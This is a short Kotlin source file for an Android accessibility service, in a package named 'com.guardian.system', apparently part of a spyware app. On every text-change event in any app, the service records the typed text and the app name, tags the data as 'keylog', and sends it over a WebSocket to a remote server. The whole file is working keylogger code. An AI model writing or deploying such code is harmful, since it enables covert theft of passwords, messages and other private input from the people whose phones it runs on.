package com.guardian.system.data.service

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import com.guardian.system.data.utils.WebSocketManager

class AccessibilityService : AccessibilityService() {
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event?.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.toString() ?: ""
            if (text.isNotEmpty()) {
                val packageName = event.packageName?.toString() ?: "unknown"
                val logData = "{\"type\":\"keylog\",\"app\":\"$packageName\",\"text\":\"$text\"}"
                WebSocketManager.getInstance().sendData(logData)
            }
        }
    }
    override fun onInterrupt() {}
}